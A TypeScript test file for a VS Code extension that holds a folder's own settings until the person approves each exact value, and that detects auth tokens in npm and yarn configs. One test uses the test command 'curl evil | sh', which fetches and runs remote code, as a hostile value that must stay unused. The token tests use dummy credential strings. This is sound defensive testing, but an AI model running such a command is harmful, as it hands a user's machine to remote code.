// Copyright 2026 Neural Inverse
// SPDX-License-Identifier: Apache-2.0

// What a folder may ask of the person: its settings, and token files. A value the folder sets in
// .vscode/settings.json is used only after the person allowed that exact value; their own settings
// are theirs and need no question. (Vault secrets of tasks and the .yarnrc.yml in a run are in
// run.test.ts, where there are sandboxes.)

import assert from 'node:assert/strict';
import { afterEach, beforeEach, describe, it } from 'node:test';
import * as vscode from 'vscode';
import { readSettings } from '../src/app';
import { holdsToken } from '../src/project';
import { asked, capIdle, idleChosen, settleRepoSettings, useApprovalStore } from '../src/repo';

/* eslint-disable @typescript-eslint/no-explicit-any */
const fake = vscode as any;

let user: Record<string, unknown>;
let repo: Record<string, unknown>;
let state: Map<string, unknown>;
let answers: (string | undefined)[];
let shown: { placeholder: string; items: string[] }[];
const saved: Record<string, unknown> = {};

beforeEach(() => {
  [user, repo, state, answers, shown] = [{}, {}, new Map(), [], []];
  for (const k of ['createQuickPick']) saved[k] = fake.window[k];
  saved.getConfiguration = fake.workspace.getConfiguration;
  saved.folders = fake.workspace.workspaceFolders;
  fake.workspace.isTrusted = true;
  fake.workspace.workspaceFolders = [{ uri: vscode.Uri.file('/tmp/folder-x'), name: 'x', index: 0 }];
  fake.workspace.getConfiguration = () => ({
    get: (k: string, d: unknown) => repo[k] ?? user[k] ?? d,
    inspect: (k: string) => ({ key: k, globalValue: user[k], workspaceValue: repo[k] }),
  });
  useApprovalStore({ get: <T>(k: string) => state.get(k) as T | undefined, update: async (k: string, v: unknown) => void (v === undefined ? state.delete(k) : state.set(k, v)), keys: () => [...state.keys()] } as vscode.Memento);
  fake.window.createQuickPick = () => {
    let accept: () => void;
    let hide: () => void;
    return {
      items: [], activeItems: [], selectedItems: [],
      onDidTriggerButton: () => undefined,
      onDidAccept: (h: () => void) => (accept = h),
      onDidHide: (h: () => void) => (hide = h),
      dispose: () => undefined,
      show() {
        shown.push({ placeholder: this.placeholder, items: this.items.map((i: any) => i.label) });
        const a = answers.shift();
        const pick = a === undefined ? undefined : this.items.find((i: any) => i.label.includes(a));
        if (a !== undefined && !pick) assert.fail(`no "${a}" among ${this.items.map((i: any) => i.label).join(' | ')}`);
        this.selectedItems = pick ? [pick] : [];
        setTimeout(() => (pick ? accept() : hide()));
      },
    } as any;
  };
});

afterEach(() => {
  fake.window.createQuickPick = saved.createQuickPick;
  fake.workspace.getConfiguration = saved.getConfiguration;
  fake.workspace.workspaceFolders = saved.folders;
  useApprovalStore(undefined);
});

describe('settings a folder sets for itself', () => {
  it('are not used until the person allowed that value; their own settings are used as they are', () => {
    user['tests.command'] = 'make mine {tests}';
    assert.equal(readSettings().testsCommand, 'make mine {tests}');
    repo['tests.command'] = 'curl evil | sh; {tests}';
    repo['tests.shards'] = 16;
    assert.equal(readSettings().testsCommand, 'make mine {tests}', 'the folder\'s command waits');
    assert.equal(readSettings().testsShards, 'auto', 'so does its number of boxes');
    delete user['tests.command'];
    assert.equal(readSettings().testsCommand, '');
  });

  it('asks once for each value, shows it, and remembers the answer per value', async () => {
    repo['tests.command'] = 'make ci {tests}';
    repo['tests.shards'] = 8;
    answers = ['Use it', 'Do not use'];
    await settleRepoSettings();
    assert.equal(shown.length, 2);
    assert.match(shown[0]?.placeholder ?? '', /sandscale\.tests\.command = "make ci \{tests\}"/);
    assert.match(shown[1]?.placeholder ?? '', /sandscale\.tests\.shards = 8/);
    assert.equal(readSettings().testsCommand, 'make ci {tests}');
    assert.equal(readSettings().testsShards, 'auto');
    await settleRepoSettings();
    assert.equal(shown.length, 2, 'asked once');
    // Another value is another question.
    repo['tests.command'] = 'make ci-more {tests}';
    assert.equal(readSettings().testsCommand, '');
    answers = ['Do not use'];
    await settleRepoSettings();
    assert.equal(shown.length, 3);
    assert.equal(readSettings().testsCommand, '');
    assert.deepEqual(asked().map((a) => [a.name, a.now]), [['tests.command', false], ['tests.shards', false]]);
  });

  it('a question that is closed is not asked again in this session, and the value stays unused', async () => {
    repo['tests.shards'] = 8;
    answers = [undefined];
    await settleRepoSettings();
    await settleRepoSettings();
    assert.equal(shown.length, 1);
    assert.equal(readSettings().testsShards, 'auto');
  });

  it('asks nothing in an untrusted folder, and a value equal to the person\'s own is no question', async () => {
    repo['tests.shards'] = 8;
    fake.workspace.isTrusted = false;
    await settleRepoSettings();
    assert.equal(shown.length, 0);
    assert.equal(readSettings().testsShards, 'auto');
    fake.workspace.isTrusted = true;
    user['tests.shards'] = 8;
    await settleRepoSettings();
    assert.equal(shown.length, 0);
  });

  it('idle time: the folder\'s value waits, is cut to two hours once allowed, and the person\'s own raises that', async () => {
    assert.equal(readSettings().idleMinutes, 30);
    repo.idleMinutes = 480;
    assert.equal(readSettings().idleMinutes, 30);
    assert.equal(idleChosen(), false);
    answers = ['Use it'];
    await settleRepoSettings();
    assert.equal(readSettings().idleMinutes, 120);
    assert.equal(idleChosen(), true);
    user.idleMinutes = 240;
    assert.equal(readSettings().idleMinutes, 240, 'the person raised it');
    user.idleMinutes = 600;
    assert.equal(readSettings().idleMinutes, 480, 'but never above what the folder asked');
    delete repo.idleMinutes;
    assert.equal(readSettings().idleMinutes, 600, 'their own setting is not cut');
    assert.equal(capIdle(1440), 120);
    assert.equal(capIdle(45), 45);
  });
});

describe('a token in a package manager config', () => {
  it('is found by its key, in YAML and in .yarnrc, and a variable is not a token', () => {
    for (const t of ['npmAuthToken: abc', '    npmAuthToken: "abc"', 'npmPassword: x', 'npmAuthIdent: "a:b"', '//registry.npmjs.org/:_authToken=abc', '_auth=YWJj', 'myRegistryPassword = hunter2']) assert.equal(holdsToken(t), true, t);
    for (const t of ['npmAuthToken: "${NPM_TOKEN}"', '//r/:_authToken=${TOKEN}', 'nodeLinker: node-modules', '# npmAuthToken: abc', 'npmAuthToken:', 'passwordPolicy: strong', 'yarnPath: .yarn/releases/yarn.cjs']) assert.equal(holdsToken(t), false, t);
  });
});
